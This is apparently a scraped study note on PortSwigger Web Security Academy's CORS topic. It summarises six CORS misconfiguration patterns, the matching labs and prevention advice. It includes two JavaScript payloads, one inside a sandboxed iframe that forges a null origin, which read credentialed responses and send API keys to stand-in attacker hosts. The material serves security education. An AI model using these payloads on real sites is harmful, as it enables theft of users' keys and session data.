# PortSwigger Web Security Academy - CORS topic + labs
Source: https://portswigger.net/web-security/cors
Scraped: 2026-11-29

## What CORS is / isn't
CORS relaxes the Same-Origin Policy (SOP normally lets a site SEND cross-origin requests but not READ
the responses). CORS is NOT a protection against CSRF, and is never a substitute for server-side auth.

## Vuln patterns + the 3 labs
### 1) Server reflects client Origin (basic origin reflection) [APPRENTICE lab]
```
GET /sensitive-victim-data   Origin: https://malicious-website.com   Cookie: sessionid=...
->
Access-Control-Allow-Origin: https://malicious-website.com
Access-Control-Allow-Credentials: true
```
Any domain can read the credentialed response. Steal API key / CSRF token:
```
var req=new XMLHttpRequest();
req.open('get','https://vuln/sensitive-victim-data',true); req.withCredentials=true;
req.onload=()=>location='//attacker/log?key='+req.responseText; req.send();
```
Lab: CORS vulnerability with basic origin reflection.

### 2) Errors parsing Origin / weak allowlist
Allowlist matched by prefix/suffix/regex. Suffix `normal-website.com` -> `hackersnormal-website.com`.
Prefix `normal-website.com` -> `normal-website.com.evil-user.net`.

### 3) Whitelisted null origin [APPRENTICE lab]
`ACAO: null` is trusted (devs add it for local dev). Browsers send `null` on cross-origin redirects,
serialized data, `file:`, and sandboxed requests. Forge it with a sandboxed iframe:
```
<iframe sandbox="allow-scripts allow-top-navigation allow-forms" src="data:text/html,<script>
  var req=new XMLHttpRequest();
  req.open('get','VULN/sensitive-victim-data',true); req.withCredentials=true;
  req.onload=()=>location='MALICIOUS/log?key='+req.responseText; req.send();
</script>"></iframe>
```
Lab: CORS vulnerability with trusted null origin.

### 4) Exploiting XSS via CORS trust
Even a "correct" CORS trust between two origins is dangerous: if `subdomain.vuln.com` is allowed
(`ACAO: https://subdomain.vuln.com; ACAC: true`) and it has XSS, inject
`https://subdomain.vuln.com/?xss=<script>cors-stuff</script>` to read the API key cross-origin.

### 5) Breaking TLS with poorly configured CORS (trusted insecure protocol) [PRACTITIONER lab]
HTTPS site also whitelists `http://trusted-subdomain.vuln.com`. Steps: victim makes any plain HTTP
request -> attacker (MITM) injects a redirect to the http subdomain -> victim's browser follows ->
attacker intercepts and returns a spoofed page containing a CORS read to `https://vuln.com` with
Origin `http://trusted-subdomain.vuln.com` -> allowed -> attacker reads the sensitive data. Defeats
HTTPS/HSTS/secure-cookies. Lab: CORS vulnerability with trusted insecure protocols.

### 6) Intranet / CORS without credentials
`ACAO: *` (no credentials) on an internal app: an external page uses a victim-in-the-intranet's
browser as a proxy to read internal resources (network location = auth).

## Prevention
Specify exact trusted origins (never reflect unvalidated); don't whitelist `null`; avoid wildcards in
internal networks; CORS is not a substitute for server-side auth/session protection (an attacker can
forge a request from any trusted origin directly).
```
